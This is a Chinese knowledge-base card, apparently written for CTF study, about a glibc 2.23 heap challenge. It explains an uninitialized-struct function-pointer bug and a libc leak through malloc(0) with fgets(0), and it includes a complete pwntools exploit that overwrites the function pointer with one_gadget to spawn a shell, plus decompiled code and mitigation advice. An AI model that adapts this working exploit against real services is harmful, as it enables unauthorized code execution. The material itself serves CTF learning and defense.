---
id: binary-pwn-heap-invalid-option-uninit-struct-funcptr-unsorted-fake-onegadget
title: 加密服务菜单堆题：create 先 malloc 结构体后校验加密方式，非法选项提前返回留下未初始化 struct（print_info 函数指针残留）；size=-1 令大小变 0，malloc(0)+fgets(0) 保留 unsorted bin 的 main_arena+88 泄露，再把 one_gadget 写进 unsorted 块伪造 struct 被 print_info 调用
type: scenario
domain: binary
path: binary/pwn/heap
technique: invalid-option-uninitialized-struct-funcptr-unsorted-bin-malloc-zero-leak-onegadget
tags:
- pwn
- heap
- uninitialized
- function-pointer
- one-gadget
- unsorted-bin
- libc-leak
- negative-size
- malloc-0
- struct
- glibc-2.23
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1346
  verified_at: '2026-12-17T05:08:27+08:00'
  notes: 已对照原文全文与图02/03核对：struct message 0x28 布局、encrypt_string 先 create_info 后校验选项、非法选项早退、size 输入 -1→0→malloc(0)+fgets(0) 保留 main_arena+88（图02 x/32gx 0x2478000）、libc=leak-0x3c4b20-88、伪造 struct flat(0,0,one_gadget,one_gadget,0,0) 两次非法选项 create 复用并调用 print_info→one_gadget 0x45216 与原文 EXP 一致。已按规则把 PoC 中 ELF 文件名的题目名改为中性 ./challenge（知识卡与 staging 草稿同步）。未设 affected_versions；未执行 PoC。
url: /docs/binary/pwn/heap/binary-pwn-heap-invalid-option-uninit-struct-funcptr-unsorted-fake-onegadget/
draft: false
kb_aliases:
- 未初始化结构体函数指针
- 非法选项提前返回 UAF
- negative size malloc(0) 泄露
- fgets 长度为 0 保留 unsorted bin
- main_arena+88 泄露
- print_info one_gadget
- 加密服务堆题
---

## 一句话结论

加密字符串服务菜单在 `encrypt_string()` 开头先 `create_info()` 分配并登记 0x28 字节的 `struct message`（含 `encrypt`/`print_info` 两个函数指针），然后才校验用户选的加密方式；选不存在的选项（如 3）会直接 return，结构体仍留在全局 `information[]` 里且字段未初始化。`view_messages()` 对未被标记 `isFreed` 的结构体调用 `information[i]->print_info()`，于是可用 unsorted bin 中的残留数据伪造结构体、把 `print_info` 填成 one_gadget 触发控制流。泄露 libc 先把明文长度输成 `-1`：`++*size` 后为 0，`malloc(0)` 拿到 0x20 块且 `fgets(ptr, 0, stdin)` 不写任何字节，unsorted bin 头 `main_arena+88` 保留下来被 `%s` 打印。

## 原理

- **保护与结构**：checksec 为 `amd64-64-little`、Partial RELRO、Canary found、NX enabled、No PIE (0x400000)。核心结构：
  ```c
  struct message {          // 0x28 字节
    char *plaintxt;         // +0
    char *ciphertxt;        // +8
    void *encrypt;          // +16
    void *print_info;       // +24
    __int32 isFreed;        // +32
    __int32 size;           // +36
  };
  ```
- **菜单功能**：1 创建（选加密方式 1 key / 2 xor，输入长度与明文，malloc 明文、密文并调用 encrypt）；2 删除（只把 `isFreed` 置 1 并 free 明文、密文，不 free 结构体）；3 查看；4 编辑；5 退出。
- **漏洞 A（未初始化 struct → 函数指针）**：`encrypt_string()` 一进来就 `*&size[4] = create_info();`（malloc 0x28 的结构体并把指针登记到全局数组），之后才判断 v1==1 / v1==2 设置 encrypt、print_info；选其他值只 `puts("Not a valid choice")` 就 return。这条早退路径没有给任何字段赋值，结构体仍算“已登记”（`information[i]` 非空），字段保留堆上内存原有的残留数据。`view_messages()` 只看 `information[i]->isFreed == 0` 就执行 `(information[i]->print_info)()`（随后才打印 plaintext/ciphertext）。
- **漏洞 B（size=-1 → size=0 → malloc(0)+fgets(0)）**：`scanf("%d", size)` 后 `*(struct+36) = ++*size`——输入 -1 时结果是 0。`plaintxt = malloc(0)`（glibc 返回最小 0x20 chunk）；`fgets(plaintxt, 0, stdin)` 长度为 0，什么都不读也不写结尾 `\0`，chunk 原内容不动；`ciphertxt = malloc(0)` 同理。`view_messages` 里 `printf("Plaintext: %s\n", ...)` 可原样读出残留字节。
- **libc 泄露**：先建一条 0x100 明文的记录并删除——按先 free 明文后 free 密文的顺序，0x100 chunk 进 unsorted bin，fd/bk 被写成 `main_arena+88`（0x7f…）。再创建一条 `size=-1` 的记录：`malloc(0)` 的 0x20 chunk 从该 unsorted 块头部切出，`fgets` 不覆盖，`struct->plaintxt` 指向含 `main_arena+88` 的块；查看时打印 Plaintext 即泄露，`libc = leak - 0x3c4b20 - 88`（libc 2.23 的 main_arena+88 偏移 0x3c4b20+88）。
- **伪造 struct 调 one_gadget**：把 one_gadget（libc 2.23 偏移 0x45216）当数据写进 0x100 明文块：`flat(0, 0, one_gadget, one_gadget, 0, 0)`（+16 encrypt、+24 print_info 都填 one_gadget，+32 isFreed=0）。删除该记录使明文块进 unsorted bin（fd/bk 只覆盖 chunk 前 16 字节，+24 的 print_info 原样保留）。再两次以非法加密方式 3 触发 create：`create_info()` 的 malloc(0x28)（0x30 chunk）从 unsorted 块切出，字段未初始化 → print_info 残留 one_gadget、isFreed 残留 0；`view_messages()` 调用 `information[i]->print_info()` → one_gadget。

## 触发条件

- 菜单程序的对象含函数指针字段、对象指针登记在全局数组，查看/使用路径会对未初始化字段解引用调用。
- 创建流程先分配对象后校验用户参数（非法参数早退不回收、不初始化字段）。
- 长度字段为有符号且 `++size` 后可为 0：`malloc(0)` + `fgets(buf, 0, ...)` 不写数据。
- glibc 2.23 类无 tcache（或 tcache 已满）：0x100 块释放进 unsorted bin，fd 指向 `main_arena+88`，且能通过 `%s` 读回。
- 有 libc 泄露后可把 one_gadget 地址作为 unsorted 残留数据伪造结构体。

## 利用步骤

1. 查保护、逆结构：0x28 的 `struct message`、`information[20]`、`view_messages` 里调 `print_info`。
2. 泄 libc：创建 size 0x100 的普通记录 → 删除（标记 isFreed 并 free 明文/密文）；再创建一条，长度输入 -1（`++size` 得 0）→ `malloc(0)` + `fgets(0)`；`view_messages` 读 Plaintext 得 `main_arena+88` → libc 基址。
3. 准备假结构体：创建 0x100 明文记录，明文 = `flat(0, 0, one_gadget, one_gadget, 0, 0)`；再建一条 0x100 记录放旁边；删除假结构体那条（index 1）→ 明文块进 unsorted bin。
4. 两次选「创建」并选非法加密方式 3：`create_info` 的 malloc 从 unsorted 块切出 struct，字段残留在内存原数据上（print_info=one_gadget、isFreed=0）。
5. 选菜单 3 调 `view_messages` → `information[i]->print_info()` 执行 one_gadget → shell。

## PoC

```python
from pwn import *

p = remote('HOST', 9004)
elf = ELF('./challenge')
libc = ELF('./libc-2.23.so')

def encrypt_string(option, size, message):
    p.sendlineafter('>', '1')
    p.sendlineafter('>', str(option))
    if option > 2:
        return 0
    p.sendlineafter('>', str(size))
    if size < 0:
        return 0
    p.sendlineafter('message: ', message)

def remove_encrypted_string(idx):
    p.sendlineafter('>', '2')
    p.sendlineafter('remove: ', str(idx))

def view_messages():
    p.sendlineafter('>', '3')

p.sendlineafter('id?\n', str(0xff))

# 1) 0x100 块 free 进 unsorted bin；size=-1 -> size=0 -> malloc(0)+fgets(0) 保留 main_arena+88
encrypt_string(1, 0xff, 'a' * 0xff)
remove_encrypted_string(0)
encrypt_string(1, -1, '')
view_messages()
p.recvuntil('Plaintext: ')
libc.address = u64(p.recv(6) + '\x00\x00') - 0x3c4b20 - 88

# 2) 假 struct 进 unsorted bin -> 非法选项建 struct 复用，print_info 残留 one_gadget
one_gadget = libc.address + 0x45216
fake_message = flat(0, 0, one_gadget, one_gadget, 0, 0)
encrypt_string(1, 0xff, fake_message)   # 1
encrypt_string(1, 0xff, '123')          # 2
remove_encrypted_string(1)
encrypt_string(3, 0, 0)                 # 非法选项：只 create_info，不初始化字段
encrypt_string(3, 0, 0)
view_messages()
p.interactive()
```

关键调用链（反编译节选）：

```c
unsigned __int64 encrypt_string() {
  print_encryption_menu();
  scanf("%d%*c", &v1);
  *&size[4] = create_info();          // 先分配结构体并登记到 information[]
  if (*&size[4]) {
    if (v1 == 1) { ... key_encrypt / print_key ... }
    else if (v1 == 2) { ... xor_encrypt / print_xor ... }
    else { puts("Not a valid choice"); return; }   // 提前返回：字段未初始化
    scanf("%d%*c", size);
    *(*&size[4] + 36LL) = ++*size;     // -1 -> 0
    plaintxt = malloc(*size);          // malloc(0)
    fgets(plaintxt, *size, stdin);     // 长度 0，不写
    ...
  }
}
int view_messages() {
  for (i = 0; i <= 19; ++i)
    if (information[i] && !information[i]->isFreed) {
      printf("Message #%d\n", i);
      (information[i]->print_info)();  // 未初始化字段被调用
      ...
    }
}
```

## 变体与关联

- 关联：[[binary-pwn-heap-uaf-unsorted-bin-libc-leak]]（unsorted bin 泄露通用卡；本卡的区别是泄露不靠悬空 show，而靠 size=-1→malloc(0)+fgets(0) 不覆写）、[[binary-pwn-heap-uaf-function-pointer-hijack]]、[[binary-pwn-heap-hacknote-content-overlaps-struct-funcptr]]、[[binary-pwn-heap-stale-slot-create-failure-uaf]]（同样利用创建失败路径遗留的槽位）。
- 变体：若 `fgets` 长度只接受正数，可找 `scanf("%d")` 后自增/无符号的回绕；glibc ≥2.26 有 tcache 时 0x100 块会先进 tcache，需先占满 tcache 才会进 unsorted bin；one_gadget 需满足调用点约束（本例 0x45216）。
- 边界：若 `create_info` 会清零结构体或提前校验字段，链不成立；one_gadget 约束不满足时换其他 one_gadget 或改打 GOT/hook。

## 检测与防御

- 先校验参数再分配；分配后清零结构体（calloc/memset）；所有错误路径释放并清空全局槽位；对长度做 `<=0` 与上限检查；函数指针只从初始化后的固定表取。
